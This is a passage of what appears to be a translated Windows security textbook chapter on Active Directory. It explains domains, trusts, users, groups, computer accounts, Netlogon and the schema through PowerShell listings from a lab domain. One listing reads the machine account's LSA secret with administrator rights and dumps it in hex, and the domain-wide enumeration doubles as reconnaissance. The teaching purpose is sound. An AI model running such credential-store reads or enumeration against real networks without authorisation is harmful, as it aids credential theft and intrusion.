Where-Object Name -Match 'Rsat.ActiveDirectory.DS-LDS.Tools'
PS> Add-WindowsCapability -Name $cap_name.Name -Online
```


*代码清单 11-1：安装远程服务器管理工具*

请注意，除非你在已加入 Windows 企业网络的计算机上运行命令（例如附录 A 中描述的网络），否则本节中的示例将无法正常工作。

#### 基本林和域信息

让我们首先收集有关我们连接到的林和域的一些基本信息。你可以通过在示例林的根 *mineral.local* 域中的计算机上执行代码清单 11-2 中的命令来跟着操作。




```
❶ PS> $forest = Get-ADForest
❷ PS> $forest.Domains
mineral.local
sales.mineral.local
engineering.mineral.local

❸ PS> $forest.GlobalCatalogs
PRIMARYDC.mineral.local
SALESDC.sales.mineral.local
ENGDC.engineers.mineral.local

❹ PS> Get-ADDomain | Format-List PDCEmulator, DomainSID, DNSRoot, NetBIOSName
PDCEmulator : PRIMARYDC.mineral.local
DomainSID   : S-1-5-21-1195776225-522706947-2538775957
DNSRoot     : mineral.local
NetBIOSName : MINERAL

❺ PS> Get-ADDomainController | Select-Object Name, Domain
Name      Domain
----      ------
PRIMARYDC mineral.local

❻ PS> Get-ADTrust -Filter * | Select-Object Target, Direction, TrustType
Target                     Direction       TrustType
------                     ---------       ---------
engineering.mineral.local  BiDirectional   Uplevel
sales.mineral.local        BiDirectional   Uplevel
```


*代码清单 11-2：列出有关林和域的一些基本信息*

我们首先使用 Get-ADForest 命令请求有关当前林的信息 ❶。返回的对象具有许多属性，但这里我们关注其中两个。Domains 属性返回林中域的域名系统（DNS）名称列表 ❷。在此示例中，它与图 11-1 中的林匹配。我们还检查 GlobalCatalogs 属性，该属性列出了所有维护共享全局目录副本的系统 ❸。我们可以使用这些信息来检查林级配置。

然后我们运行 Get-ADDomain 命令，该命令返回有关当前系统所连接域的信息 ❹。在这里，我们选择四个属性。第一个是 PDCEmulator，即*主域控制器（PDC）模拟器*的 DNS 名称。PDC 曾经是本地域中的主域控制器，曾作为权威用户数据库。（备份域控制器作为辅助数据库，以防 PDC 宕机。）随着 Active Directory 的引入，无需 PDC 即可更均匀地分配身份验证工作负载。然而，Windows 仍然给予 PDC 模拟器优先处理；例如，当你更改密码时，操作系统总是会首先尝试在 PDC 上更改。PDC 还运行旧版 Netlogon 服务，以与旧版 Windows 向后兼容。

下一个属性是 DomainSID。此 SID 用作域中所有其他用户和组 SID 的基础。它等同于我们在第 10 章中看到的机器 SID，但它适用于整个网络。最后两个属性是 DNSRoot 和 NetBIOSName。这些是域的根 DNS 名称和简单域名，Windows 出于遗留支持原因保留它们。

这种遗留支持的一个典型例子涉及域中用户的命名方式。正式来说，您应使用完全限定名称来引用用户，即*用户主体名称（UPN）*，其形式为*alice@mineral.local*。然而，在您登录计算机时使用的用户界面中，通常不会输入UPN作为用户名；相反，您会输入类似*MINERAL\alice*的内容，我们称之为*下级登录名*。

接下来使用 Get-ADDomainController 命令❺列出当前示例域的域控制器。代码清单 11-2 中只有 PRIMARYDC 一个条目。林可以包含多个域，因此还可用 Get-ADTrust 命令❻查看当前域配置的信任；本例的信任均为双向。Uplevel 表示对方属于基于 AD 的 Windows 域类型，Downlevel 则是旧式 Windows 域类型。方向字段相对于被查询的本域解释，类型字段不能单独区分父子域、快捷、外部或林信任。直接枚举本域的 TDO 也不等于已经枚举整个林的所有可传递认证路径。

#### 用户

现在，我们列出存储在Active Directory服务器上的用户账户信息。我们可以使用Get-ADUser命令来实现，如代码清单 11-3所示。




```
PS> Get-ADUser -Filter * | Select-Object SamAccountName, Enabled, SID
SamAccountName Enabled SID
-------------- ------- ---
Administrator     True S-1-5-21-1195776225-522706947-2538775957-500
Guest            False S-1-5-21-1195776225-522706947-2538775957-501
krbtgt           False S-1-5-21-1195776225-522706947-2538775957-502
bob               True S-1-5-21-1195776225-522706947-2538775957-1108
alice             True S-1-5-21-1195776225-522706947-2538775957-1110
```


*代码清单 11-3：显示Active Directory服务器上的用户*

使用Get-ADUser类似于使用Get-LocalUser，但您需要指定一个过滤器。在代码清单 11-3中，我们指定*以获取所有用户，但在真实网络中，您会发现过滤对于减少输出至关重要，因为Active Directory服务器可能包含成百上千个用户。

输出显示每个用户的纯用户名（在SamAccountName列中）、用户是否启用以及其SID。与本地用户一样，每个SID都有一个公共前缀，应与代码清单 11-2中的域SID匹配。

用户的密码存储在Active Directory服务器上的一个特殊只写属性中。我们无法从域控制器外部读取此密码，除非通过目录备份或在域控制器之间复制目录时。

#### 组

要列出Active Directory服务器中的安全组，我们可以使用Get-ADGroup命令（代码清单 11-4）。




```
PS> Get-ADGroup -Filter * | Select-Object SamAccountName, SID, GroupScope
SamAccountName    SID                                           GroupScope
--------------    ---                                           ----------
Administrators    S-1-5-32-544                                  DomainLocal
Users             S-1-5-32-545                                  DomainLocal
Guests            S-1-5-32-546                                  DomainLocal
--snip--
Enterprise Admins S-1-5-21-1195776225-522706947-2538775957-519  Universal
Cert Publishers   S-1-5-21-1195776225-522706947-2538775957-517  DomainLocal
Domain Admins     S-1-5-21-1195776225-522706947-2538775957-512  Global
Domain Users      S-1-5-21-1195776225-522706947-2538775957-513  Global
--snip--
```


*代码清单 11-4：显示Active Directory服务器上的组*

注意，输出包括*BUILTIN*组（如*Administrators*）和域组（如*Enterprise Admins*）。您可以根据组SID前缀使用的域SID轻松区分这些组类型。在此示例中，域SID前缀为S-1-5-21-1195776225-522706947-2538775957。

域控制器的 Builtin 容器中包含一组内置本地组，例如 BUILTIN\Administrators。它们与成员计算机自身的本地内置组具有不同的成员管理及适用范围。即使名称或众所周知的 SID 相同，也不能据此认为域控制器上的成员分配会自动成为所有成员机的本地组成员关系。域安全组是否出现在某个安全上下文中，同样取决于组作用域、成员关系、认证与资源域的处理规则。

普通 AD 组具有全局、通用和域本地三种作用域。全局组通常包含本域账户及本域全局组，可用于其他适用信任域的资源授权。域本地组可以包含来自本林及受信任域的适用账户和组，也可以包含本域域本地组，但主要用于其定义域中的资源授权。作用域不决定对象能否被 LDAP 查询到。SAMR 对组对象和别名对象的表示属于另一套接口视角，不能直接等同于所有 AD 组语义。

通用组可以包含同一林中不同域的账户、全局组及通用组，并用于本林和适用信任林中的资源授权。它不是可以包含任意受信任林主体的无限制组。通用组成员关系也是全局编录及跨域授权处理中需要考虑的信息。

以默认 Enterprise Admins 和 Domain Admins 组为例。Enterprise Admins 是定义于林根域的特权组，在现代 AD DS 环境中采用通用作用域，可以包含符合成员规则的林内主体。它在默认安全配置中具有林级管理能力，但能够执行哪些操作还与实际权限分配及保护规则有关，不应描述为包含任意来源的用户。

Domain Admins 是各域分别维护的全局安全组，成员必须满足全局组的本域成员规则。默认配置赋予它本域中的重要管理能力；其他域也可以按照适用信任及授权规则使用该组的 SID。这里需要区分组的成员范围、默认管理权限和具体资源的有效权限。

当你枚举别名对象时，SAM 远程服务会返回域本地组，而在枚举组对象时，则返回通用组和全局组。你可能会觉得奇怪，为什么该服务将通用组作为组对象返回；毕竟，用于操作组对象成员的 API 允许你仅使用域的相对 ID 指定成员，这阻止了你通过 SAM 远程服务修改包含域外成员的通用组。无论如何，你都不应真正使用 SAM 远程服务来管理 Active Directory 域。

你可以使用 `Get-ADGroupMember` 命令列出 Active Directory 服务器组的成员，如 代码清单 11-5 所示。




```
PS> Get-ADGroupMember -Identity Administrators | Select Name, objectClass
Name              objectClass
----              -----------
Domain Admins     group
Enterprise Admins group
Administrator     user

PS> Get-LocalGroupMember -Name Administrators
ObjectClass Name                   PrincipalSource
----------- ----                   ---------------
Group       MINERAL\Domain Admins  ActiveDirectory
User        MINERAL\alice          ActiveDirectory
User        GRAPHITE\admin         Local
User        GRAPHITE\Administrator Local
```


*代码清单 11-5：显示加入域后的* Administrators *组成员*

在这里，我们枚举了域控制器上 *BUILTIN\Administrators* 组的成员。由于这是一个 *BUILTIN* 组，用户只有在向域控制器进行身份验证后才会获得该组的成员资格。

然而，当你将计算机加入域时，可以修改该计算机上的本地组以包含域组。例如，当我们使用 `Get-LocalGroupMember` 列出本地 *BUILTIN\Administrators* 组的成员时，会看到域中的 *Domain Admins* 组已被添加为成员。这反映了域成员计算机的常见默认本地组配置；实际管理范围取决于各成员计算机当前的本地组成员关系和适用策略。不能仅凭用户属于域内某个管理组，就认为其对每台计算机均具有相同的有效本地管理权限。

#### 计算机

加入域时，需要在目标域中创建或按适用规则重用计算机账户。计算机账户是具有独立安全主体身份的目录对象，而不是执行域加入的用户账户。成功完成加入并取得机器凭据后，计算机可以用自身身份向域服务认证，例如访问适用的组策略资源。计算机身份验证与后来登录该计算机的用户身份验证需要分别理解。

你可以使用 `Get-ADComputer` 命令列出 Active Directory 服务器上的计算机账户，如 代码清单 11-6 所示。




```
PS> Get-ADComputer -Filter * | Select-Object SamAccountName, Enabled, SID
SamAccountName Enabled SID
-------------- ------- ---
PRIMARYDC$        True S-1-5-21-1195776225-522706947-2538775957-1000
GRAPHITE$         True S-1-5-21-1195776225-522706947-2538775957-1104
CINNABAR$         True S-1-5-21-1195776225-522706947-2538775957-1105
TOPAZ$            True S-1-5-21-1195776225-522706947-2538775957-1106
PYRITE$           True S-1-5-21-1195776225-522706947-2538775957-1109
HEMATITE$         True S-1-5-21-1195776225-522706947-2538775957-1113
```


*代码清单 11-6：显示计算机账户的 SID*

如输出所示，计算机账户名称通常以美元符号（$）结尾，这使得区分计算机账户和用户账户变得容易。我们还可以再次看到，SID 使用域 SID 作为前缀。（计算机本身继续在本地 SAM 数据库中存储其独立的机器 SID。）

计算机账户具有用于域认证的长期凭据，域成员通过适用机制自动管理机器账户密码。默认机器账户密码年龄策略为 30 天；这是成员发起密码更新的常见周期，并不是域控制器在第 30 天无条件使离线机器失效，也不保证更新请求在网络中断时成功。计算机在本地以受保护的 LSA 秘密等机制维护相应凭据，无需用户每次登录时输入机器密码。

##### 补充原理：域加入、机器身份与 Netlogon 安全通道

域加入建立的是成员计算机与 AD 域之间的持续身份关系，而不是让每个本地用户自动成为域用户。普通在线域加入可以从以下职责理解：发现适用的域控制器，使用获准的管理或部署身份处理计算机对象，在域端与本机建立一致的机器账户凭据及成员状态，再由成员使用自身凭据执行适用的域认证。具体内部操作顺序随加入方式及版本而变化；离线域加入采用预置配置的不同流程。

![域成员身份、Netlogon 与 Kerberos](./image/diagrams/windows-domain-member-trust.svg)

*补充示意图：计算机账户的身份状态在域端与本机对应。Netlogon 安全通道和 Kerberos 票据机制是基于适用凭据开展的不同协议交互；用户的 Kerberos 初始认证也具有独立身份。图不表示固定的域加入消息序列。*

| 状态或对象 | 职责 |
| --- | --- |
| 加入操作的执行者 | 依据委派权限与安全策略完成计算机账户相关操作 |
| AD 中的 computer 对象 | 表示计算机的域安全主体、账户属性及认证材料 |
| 本机的域成员状态 | 记录域归属与受保护的机器凭据等必要状态 |
| Netlogon 安全通道 | 基于双方共享的机器账户秘密建立的经认证的 RPC 安全关系 |
| 机器 Kerberos 凭据 | 计算机以自身账户身份取得的票据与会话凭据 |
| 用户 Kerberos 凭据 | 用户作为独立安全主体获得的认证凭据 |

计算机账户密码用于建立机器的长期身份关系。Netlogon Remote Protocol（MS-NRPC）可以在适用的共享秘密基础上建立安全通道会话密钥，并按协商和策略要求保护 RPC 交互。成员服务器使用这一通道与 DC 进行适用的传递认证（Pass-Through Authentication）等操作。例如，成员服务器处理域账户的 NTLM 网络认证时，可以请求权威 DC 验证该用户的认证信息，并取得适用的用户验证信息。机器通道的认证主体是成员计算机；被验证的用户则是另一个安全主体。

安全通道也不是一条永远保持连接的 TCP 隧道。它表示相应的 Netlogon 安全关系和协议会话状态，需要时可以重新建立。现代域安全要求对 Netlogon RPC 的完整性和机密性等保护进行约束。共享机器凭据与本次协商得到的会话密钥不能混为一谈。

Kerberos 的 AS、TGS、AP 交换拥有自身的认证及密钥体系。普通用户以自己的凭据从 KDC 取得 TGT，再申请服务票据，并不意味着每次票据请求都通过成员服务器的 Netlogon 安全通道传输。计算机也可以作为 Kerberos 客户端申请自身票据。因此，应区分发现 DC、验证机器身份、验证用户身份，以及目标资源的最终访问检查。

现代 Windows 对已有计算机账户的重用增加了安全检查。从 2022 年 10 月起的域加入加固更新引入了额外的账户所有权等约束，后续版本又提供适用的可信所有者策略。仅能找到同名账户或拥有部分对象写权限，并不足以保证域加入成功。旧版教材描述的行为应结合当前补丁与安全配置理解，不应为了兼容旧流程直接关闭安全保护。

参考：[MS-NRPC：Pass-Through Authentication](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-nrpc/70697480-f285-4836-9ca7-7bb52f18c6af)、[Active Directory domain join permissions](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/active-directory-domain-join-permissions)、[计算机账户重用相关错误](https://learn.microsoft.com/en-us/troubleshoot/windows-server/active-directory/failure-when-you-use-an-existing-computer-account-to-join-a-domain)、[机器账户密码更新策略](https://learn.microsoft.com/en-us/windows/security/threat-protection/security-policy-settings/domain-member-disable-machine-account-password-changes)。

代码清单 11-7 展示了如何使用 `Get-LsaPrivateData` 命令查询计算机的 LSA 秘密。你需要以管理员身份运行此命令。它与我们在上一章中看到的 `Get-LsaSecret` 命令类似，只是我们无需手动打开策略和秘密对象。




```
PS> Get-LsaPrivateData '$MACHINE.ACC' | Out-HexDump -ShowAll
          00 01 02 03 04 05 06 07 08 09 0A 0B 0C 0D 0E 0F  - 0123456789ABCDEF
-----------------------------------------------------------------------------
00000000: 00 00 00 01 5F 5D 25 70 36 13 17 41 92 57 5F 50  - ...._]%p6..A.W_P
00000010: 89 EA AA 35 03 00 00 00 00 00 00 00 94 B1 CD 81  - ...5............
00000020: 98 86 67 2A 31 17 1B E1 2F 5D 78 48 7B ED 0C 95  - ..g*1.../]xH{...
--snip--
```




*代码清单 11-7：查询 $MACHINE.ACC LSA 秘密*

LSA 会混淆秘密对象的内容，因此仅读取该值不足以提取用于计算机账户的密码。

我们已经对 Active Directory 服务器配置进行了高层探索。现在让我们从低层查看目录的配置方式，以便理解其安全机制。

### 对象与可分辨名称

虽然可以使用 ActiveDirectory 模块中的命令访问用户配置，但这些命令隐藏了 Active Directory 服务器的底层结构。实际上，目录由多个条目组成，并以层次树的形式组织，如图 11-2 所示。

![img](./image/03.PART%20III%20THE%20LOCAL%20SECURITY%20AUTHORITY%20AND%20AUTHENTICATION/Figure11-2.webp)

图 11-2：Active Directory 服务器的结构

目录中包含多种类型的条目，本节重点关注用于存储用户配置的*对象*。要引用树中的某个对象，需要使用它的*可分辨名称*（Distinguished Name，DN）。DN 在目录中必须唯一，由一个或多个*相对可分辨名称*（Relative Distinguished Name，RDN）组成，各部分之间以逗号分隔。在 Active Directory 服务器中，常见的 RDN 类型包括：

C　　国家/地区名称

CN　 通用名称

DC　 域组件

O　　组织名称

OU　 组织单位名称

ST　 州或省名称

例如，目录根部的域对象❶，其 DN 为 `DC=mineral,DC=local`。其中，`DC` 表示域组件（Domain Component），每个部分对应 DNS 名称中的一个组件。组合起来，这个 DN 表示 DNS 域名 *mineral.local*。

根对象之下是用于描述域配置的对象树。图 11-2 只展示了其中三个对象。`CN` 表示通用名称（Common Name），通常用于为对象提供一个易读的名称。`CN=Users` 对象❷包含域中的用户和组对象；另外两个对象 `CN=Builtin` 和 `CN=Computers`，则分别包含 BUILTIN 域中的组账户和计算机账户列表。

要引用 Users 对象，需要使用它的完整 DN：`CN=Users,DC=mineral,DC=local`。用户对象还可以包含其他对象，但更常见的情况是，用户对象本身包含一组用于描述用户配置的属性值❸。例如，用户对象可以包含 `userPrincipalName` 属性，用于表示该用户在 Active Directory 中的 UPN。

目录对象具有由系统分配的 objectGUID，用于持久标识对象。DN 则表示当前的命名位置，移动或重命名可能改变 DN，而同一对象的 objectGUID 通常保持不变。安全主体还具有 objectSid 用于授权标识；其跨域变化规则与 objectGUID 不同。不能将 LDAP 路径、实例 GUID 与安全主体 SID 混用。

图中还展示配置 NC ❹ 和架构 NC ❺。两者在 DN 命名形式上与林根域存在层次关系，却分别构成独立的命名上下文和复制分区。配置 NC 保存林级配置，架构 NC 定义目录数据模型。子域 DC 同样承载这些林级分区，但其 defaultNamingContext 指向本域。

#### 枚举目录对象

Active Directory 的默认安装使用一组约定的 DN 来定位配置对象和架构对象。不过，管理员可以更改这些名称，也可以向数据库中添加新的目录分区。因此，Active Directory 服务器会公开一个特殊的目录条目，称为根目录系统代理特定条目（Root DSA-Specific Entry，RootDSE），其中包含目录的高级配置信息。

代码清单 11-8 展示了如何使用 `Get-ADRootDSE` 命令访问当前域的 RootDSE 条目。

```
PS> Get-ADRootDSE | Format-List '*NamingContext'
configurationNamingContext : CN=Configuration,DC=mineral,DC=local
defaultNamingContext       : DC=mineral,DC=local
rootDomainNamingContext    : DC=mineral,DC=local
schemaNamingContext        : CN=Schema,CN=Configuration,DC=mineral,DC=local
```

*代码清单 11-8：检查当前域的 RootDSE 条目*

这些属性返回的是命名上下文的 DN。命名上下文代表目录中的顶级对象。利用这些命名上下文，可以通过 `Get-ADObject` 查询 Active Directory 服务器中的对象（代码清单 11-9）。

```
❶ PS> $root_dn = (Get-ADRootDSE).defaultNamingContext
❷ PS> Get-ADObject -SearchBase $root_dn -SearchScope OneLevel -Filter * |
Select-Object DistinguishedName, ObjectClass
DistinguishedName                                ObjectClass
-----------------                                -----------
❸ CN=Builtin,DC=mineral,DC=local                   builtinDomain
CN=Computers,DC=mineral,DC=local                 container
OU=Domain Controllers,DC=mineral,DC=local        organizationalUnit
CN=ForeignSecurityPrincipals,DC=mineral,DC=local container
--snip--

❹ PS> Get-ADObject -Identity "CN=Builtin,$root_dn" | Format-List
DistinguishedName : CN=Builtin,DC=mineral,DC=local
Name              : Builtin
ObjectClass       : builtinDomain
ObjectGUID        : 878e2263-2496-4a56-9c6e-7b4db24a6bed

❺ PS> Get-ADObject -Identity "CN=Builtin,$root_dn" -Properties * | Format-List
CanonicalName        : mineral.local/Builtin
CN                   : Builtin
--snip--
```

*代码清单 11-9：查询 Active Directory 服务器中的对象*

首先，从 RootDSE 获取默认域命名上下文❶。该值是域根对象的 DN，可以作为后续查询的搜索基点。

接着，使用 `Get-ADObject` 查询根对象的直接子对象❷。该命令提供多个参数来限定查询范围。`SearchBase` 参数指定搜索起点；这里传入默认域命名上下文。虽然本例中可以省略该参数，但在查询目录中的其他分支时，它会很有用。

`SearchScope` 参数用于控制搜索范围：`Base` 只返回搜索基点对象本身，`OneLevel` 只返回它的直接子对象，`Subtree` 则递归搜索整个子树。`Filter` 参数用于筛选返回结果；本例使用 `*`，表示不限制对象类型。

输出包含 `DistinguishedName` 和 `ObjectClass` 两个属性❸。`ObjectClass` 表示对象所属的架构类，我们将在后面的“Active Directory 架构”一节中介绍。要查询特定对象，可以将它的 DN 传给 `Identity` 参数❹。返回结果以 PowerShell 属性的形式呈现目录对象的属性。例如，`objectGUID` 属性保存了对象的唯一标识符。

本例中，命令只返回了四个属性。这是出于性能考虑：默认情况下，查询只返回一部分属性，因为某些属性的值可能很大。若要查询更多属性，可以通过 `Properties` 参数指定属性名称列表；传入 `*` 则会请求所有属性❺。


#### 访问其他域中的对象

如果你位于林中的一个域的计算机上，并想访问另一个域的 Active Directory 服务器，该怎么办？你可能会尝试使用感兴趣对象的可分辨名称，如 代码清单 11-10 所示。




```
PS> Get-ADObject -Identity 'CN=Users,DC=sales,DC=mineral,DC=local'
Get-ADObject : Cannot find an object with identity: 'CN=Users,DC=sales,
DC=mineral,DC=local' under: 'DC=mineral,DC=local'.
```


*代码清单 11-10：尝试访问另一个域的 Active Directory*

如你所见，尝试访问另一个域 Active Directory 服务器中的对象会失败；命令尝试搜索具有指定可分辨名称的子对象，但找不到。

要查看另一个域的 Active Directory 服务器，你有几个选项，如 代码清单 11-11 所示。




```
PS> $dn = 'CN=Users,DC=sales,DC=mineral,DC=local'
❶ PS> $obj_sales = Get-ADObject -Identity $dn -Server SALES -Properties *
PS> $obj_sales.DistinguishedName
CN=Users,DC=sales,DC=mineral,DC=local

❷ PS> $obj_gc = Get-ADObject -Identity $dn -Server :3268 -Properties *
PS> $obj_gc.DistinguishedName
CN=Users,DC=sales,DC=mineral,DC=local

❸ PS> ($obj_sales | Get-Member -MemberType Property | Measure-Object).Count
28
PS> ($obj_gc | Get-Member -MemberType Property | Measure-Object).Count
25
```


*代码清单 11-11：访问另一个域中 Active Directory 服务器的对象*

第一个选项是使用 `Get-ADObject` 并指定 `Server` 参数来显式指定目标域 ❶。此参数接受域的简单名称或 DNS 名称，以及域内域控制器的主机名。在此例中，我们指定 `SALES`，由于该域属于我们的林，查询会返回合适的域控制器。

第二个选项是查询全局编录。如 代码清单 11-2 所示，域中的服务器使用从其他 Active Directory 服务器复制的数据来管理此编录。通过将众所周知的端口 3268 指定为 `Server` 参数来选择全局编录 ❷。在此例中，我们不指定域或服务器名称，默认选择当前域中的全局编录。但如果你愿意，可以通过在端口前加上域名来查询另一个域中的全局编录。

需要记住的一点是，全局编录仅包含 Active Directory 服务器中完整数据的子集。如果我们计算返回的属性数量，可以看到对象包含 28 个属性 ❸，而全局编录版本仅返回 25 个。对于某些对象类，属性数量的差异可能更加显著。

你可能会想：为什么不直接查询域以获取 Active Directory 信息呢？基本上，这是位置的问题。你运行命令的域可能位于世界的另一端，与目标域通过高延迟卫星链路连接。直接查询目标可能缓慢、昂贵，或两者兼有。相比之下，本地全局编录可能位于隔壁办公室的域控制器上，这提供了便利，即使它不会提供相同级别的详细信息。

### 架构（Schema）

AD DS 架构定义对象类、属性及其约束。objectClass 是多值属性，可表达对象的类层次；objectCategory 是另一个单值属性，用于表达适用的对象类别。以 group 为例，对象可以具有 top 和 group 等类信息，但 objectCategory 与 objectClass 不能简单视为同一个字段。

每个对象类别都有对应的架构类型。架构可以将这些类型组织成层次结构，如 图 11-3 所示。

![img](./image/03.PART%20III%20THE%20LOCAL%20SECURITY%20AUTHORITY%20AND%20AUTHENTICATION/Figure11-3.webp)

图 11-3：`group`、`user` 和 `computer` 类别的架构层次结构

所有架构类别类型都派生自一个基础类型，即 `top` 类 ❶，每个类别对象的 `subClassOf` 属性指定了其派生自的类别。例如，`group` 类型 ❷ 将 `top` 指定为其唯一的 `subClassOf` 值。

每个类别类型还可以包含一个属性列表，列出该类别实例可以包含的属性 ❸。该列表分为 `mustContain`（必选属性）和 `mayContain`（可选属性）。在 图 11-3 中，例如，`mustContain` 属性包含必选的 `groupType` 属性，用于指示组是通用（Universal）、全局（Global）还是域本地（DomainLocal）。然而，`member` 属性（包含组成员列表）是可选的，因为组可能没有成员。

systemMustContain 和 systemMayContain 是架构类定义中的系统维护列表，分别参与计算必需属性和可选属性集合。它们自身的修改受到系统限制，但不表示所列的每一个实例属性只能由服务器修改。实例属性的写入由属性定义、目录服务约束和访问控制共同决定。

并非所有类别架构类型都像 `group` 一样简单。例如，`user` 类 ❹ 是 `organizationalPerson` 的子类，而 `organizationalPerson` 本身是 `person` 的子类，`person` 又是 `top` 的子类。这些架构类别类型中的每一个都可以为最终的子类对象贡献必选和可选属性。

一个类别还可以包含辅助类别列表，通过 `auxiliaryClass` 和 `systemAuxiliaryClass` 属性定义 ❺。我们可以使用这些类别为架构类别添加额外属性，而无需将其纳入继承层次结构。

每个类别都有一个 `objectClassCategory` 属性，用于定义该类别的使用方式。它可以是以下值之一：

结构类（Structural）  用于定义可实例化的目录对象结构，实例仍需满足架构及父子关系等创建约束。

抽象类（Abstract）  该类仅用于继承。

辅助类（Auxiliary）  为适用对象类贡献属性定义等信息，而不是作为普通独立结构类实例创建。

另一种类型 `Class88` 表示在最早的 LDAP 规范中定义的类别。只有某些系统类别使用此类型，新的架构类别不应使用它。

> **补充阅读**：对象实例的类与属性、NC 复制范围、组作用域与组成员关系，可结合《Active Directory, 5th Edition》第 1 卷第 2、4、5 章阅读。本章侧重 Windows 授权视角：目录中存在某个对象或属性不意味着任何客户端都有权访问；组的当前成员关系也不等于某个已建立安全上下文的令牌内容。参见 [MS-ADTS](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/) 和 [Active Directory Security Groups](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/understand-security-groups)。

#### 检查架构

我们可以使用与检查用户或组对象相同的工具来检查架构。管理员还可以修改架构以添加新类型和属性。例如，Exchange 邮件服务器可能会修改其安装所在的 Active Directory 服务器，为用户对象添加额外的电子邮件地址属性。

由于架构是目录的一部分，我们可以使用 `Get-ADObject` 命令来检查它，如 代码清单 11-12 所示。




```
❶ PS> $schema_dn = (Get-ADRootDSE).schemaNamingContext
PS> Get-ADObject -SearchBase $schema_dn -SearchScope OneLevel -Filter * |
Sort-Object Name | Select-Object Name, ObjectClass
Name                    ObjectClass
----                    -----------
❷ account                 classSchema
Account-Expires         attributeSchema
Account-Name-History    attributeSchema
--snip--

❸ PS> Get-ADObject -SearchBase $schema_dn -Filter {
    ObjectClass -eq "classSchema"
} -Properties * | Sort-Object Name |
Format-List Name, {[guid]$_.schemaIDGUID}, mayContain,
mustContain, systemMayContain, systemMustContain, auxiliaryClass,
systemAuxiliaryClass, SubClassOf
Name                  : account
❹ [guid]$_.schemaIDGUID : 2628a46a-a6ad-4ae0-b854-2b12d9fe6f9e
❺ mayContain            : {uid, host, ou, o...}
mustContain           : {}
systemMayContain      : {}
systemMustContain     : {}
❻ auxiliaryClass        : {}
systemAuxiliaryClass  : {}
❼ SubClassOf            : top
--snip--

❽ PS> Get-ADObject -SearchBase $schema_dn -Filter {
    lDAPDisplayName -eq "uid"
} -Properties * | Format-List adminDescription, {[guid]$_.schemaIDGUID},
attributeSyntax, oMSyntax, oMObjectClass
adminDescription      : A user ID.
[guid]$_.schemaIDGUID : 0bb0fca0-1e89-429f-901a-1413894d9f59
attributeSyntax       : 2.5.5.12
oMSyntax              : 64
oMObjectClass         :
```


*代码清单 11-12：枚举架构对象*

我们首先查询架构命名上下文下的所有对象，并将其显示到 shell 中 ❶。输出显示每个架构对象的名称及其对象类别 ❷。我们可以看到两个类别，`classSchema` 和 `attributeSchema`，它们分别表示对象类别和属性的架构类型。

接下来，我们再次查询架构对象和属性，但这次我们使用过滤器仅选择 `ObjectClass` 属性等于 `classSchema` 的对象 ❸。`Filter` 属性接受 PowerShell 风格的表达式，可以根据对象的属性过滤返回的对象。服务器会评估此过滤器以提高性能，因为它不会返回不符合过滤条件的对象。

请注意，过滤器字符串不是完整的 PowerShell 脚本，尽管它使用类似的语法，因此您无法在过滤器中执行复杂的脚本操作。ActiveDirectory 模块中的命令还支持 `LDAPFilter` 参数，该参数使用 LDAP 规范中相对不太直观的过滤语法。（从技术上讲，即使您使用 `Filter` 参数，PowerShell 也会在将查询发送到 LDAP 服务器之前将其转换为 LDAP 过滤器，因为 Active Directory 目前还不能直接执行 PowerShell 代码。）

返回的类对象显示在控制台中，我已在其中高亮了一些重要属性。首先是 `schemaIDGUID` 属性❹，它表示架构类型的唯一标识符。Microsoft 记录了大多数此类架构标识符，但管理员也可以自行添加。目录将 `schemaIDGUID` 属性存储为字节数组，因此我们将其转换为 `guid` 对象以便更轻松地查看值。

请注意，`schemaIDGUID` 不会与分配给对象的 `objectGUID` 属性匹配。`objectGUID` 在目录中应是唯一的，但不一定全局唯一。而 `schemaIDGUID` 在所有 Active Directory 服务器实例中应具有相同的值。

接下来的四个属性❺表示该类可以包含的属性列表。在本例中，只有 `mayContain`（可选类属性列表）包含值。每个条目通过一个在 Active Directory 服务器中唯一的名称进行标识。

然而，这些列表并非详尽无遗；除此之外，该类还可能包含来自其配置的辅助类的属性（尽管在此示例中，没有列出任何辅助类❻）。它还会包含从父类继承的任何属性，您可以在 `SubClassOf` 属性❼中找到这些属性。要获取类可以包含的完整属性列表，您需要枚举整个继承链以及所有辅助类。

由于 `lDAPDisplayName` 属性值是唯一的，我们可以通过指定特定的属性值来返回属性的架构类型。在本例中，我们使用属性列表中的第一个值 `uid`❽，并显示架构类型的一些属性，包括属性描述和 `schemaIDGUID`。

#### 访问安全属性

正如您刚才所见，手动检查架构是一个复杂的过程。尽管如此，我们仍需理解架构以分析目录的安全性。为此，`NtObjectManager` 模块附带了一些命令，用于返回架构的安全特定属性。代码清单 11-13 展示了这些命令中最简单的一个，即 `Get-DsSchemaClass`。




```
PS> Get-DsSchemaClass | Sort-Object Name
Name              SchemaId                             Attributes
----              --------                             ----------
account           2628a46a-a6ad-4ae0-b854-2b12d9fe6f9e 7
aCSPolicy         7f561288-5301-11d1-a9c5-0000f80367c1 17
aCSResourceLimits 2e899b04-2834-11d3-91d4-0000f87a57d4 5
aCSSubnet         7f561289-5301-11d1-a9c5-0000f80367c1 26
--snip--
```


*代码清单 11-13：枚举所有架构类*

当我们不指定任何参数时，该命令会从架构中查找所有类类型对象并返回它们。输出显示每个类型的 LDAP 名称和架构标识符，以及该类型可以包含的属性总数，包括所有必需属性和系统属性。

> 注意
>
> *根据架构的复杂性和网络速度，查询所有架构类型可能需要一些时间。然而，一旦命令下载了这些类型，它就会缓存它们，因此在同一个 PowerShell 会话中下次请求时，您应该会收到快速响应。*

代码清单 11-14 展示了如何使用模块的命令检查账户类型。




```
PS> $cls = Get-DsSchemaClass -Name "account"
PS> $cls | Format-List
Name        : account
CommonName  : account
Description : The account object class is used to define entries...
SchemaId    : 2628a46a-a6ad-4ae0-b854-2b12d9fe6f9e
SubClassOf  : top
Category    : Structural
Attributes  : {uid, host, ou, o...}

❶ PS> $cls.Attributes
Name        Required System
----        -------- ------
uid            False  False
host           False  False
ou             False  False
o              False  False
l              False  False
seeAlso        False  False
description    False  False

❷ PS> $cls.Attributes | Get-DsSchemaAttribute
Name        SchemaId                             AttributeType
----        --------                             -------------
uid         0bb0fca0-1e89-429f-901a-1413894d9f59 String(Unicode)
host        6043df71-fa48-46cf-ab7c-cbd54644b22d String(Unicode)
ou          bf9679f0-0de6-11d0-a285-00aa003049e2 String(Unicode)
